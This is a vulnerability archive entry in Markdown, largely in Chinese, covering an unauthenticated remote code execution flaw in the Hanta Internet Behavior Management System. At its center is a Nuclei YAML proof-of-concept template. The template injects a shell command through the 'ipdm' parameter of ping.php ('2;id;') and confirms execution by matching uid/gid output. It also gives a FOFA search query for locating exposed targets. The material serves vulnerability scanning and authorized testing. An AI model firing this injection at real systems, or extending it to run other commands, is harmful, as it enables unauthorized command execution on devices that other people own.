---
title: 'hanta-rce: Hanta Internet Behavior Management System - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hanta Internet Behavior Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hanta-rce.yaml
biupoc_url: https://poc.biu.life/ti/kY25PB7uqVHOkRXfesjOlDBhxmU8pVz9_liCY1xnKXi31B3EsTF8886p1pdxW1IeFPwb7GPtgmBbcmxx2kT7Uh6iyVbkZorVd5iCgnZXTJ4oEq1mATXQhp0STH99Xokr
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hanta-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# hanta-rce: Hanta Internet Behavior Management System - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kY25PB7uqVHOkRXfesjOlDBhxmU8pVz9_liCY1xnKXi31B3EsTF8886p1pdxW1IeFPwb7GPtgmBbcmxx2kT7Uh6iyVbkZorVd5iCgnZXTJ4oEq1mATXQhp0STH99Xokr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hanta Internet Behavior Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hanta Internet Behavior Management System is vulnerable to RCE.

## PoC

```yaml
id: hanta-rce

info:
  name: Hanta Internet Behavior Management System - Remote Code Execution
  author: momika233
  severity: high
  description: Hanta Internet Behavior Management System is vulnerable to RCE.
  classification:
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="汉塔科技上网行为管理系统"
  tags: hanta,rce,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/dgn/dgn_tools/ping.php?ipdm=2;id;"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022039f4dcaa0edb2388a57a4590883df138d4b9eb136c9f9d1b6246dbdc7857cd53022100e99a1096e8b69dcb80908d06d24252ba93a0b9af7a48f18f64293dae4fb0cfe8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hanta-rce-hanta-internet-behavior-management-system-remote-code-execution.yaml`](../../pocs/2025/2025_hanta-rce-hanta-internet-behavior-management-system-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hanta-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
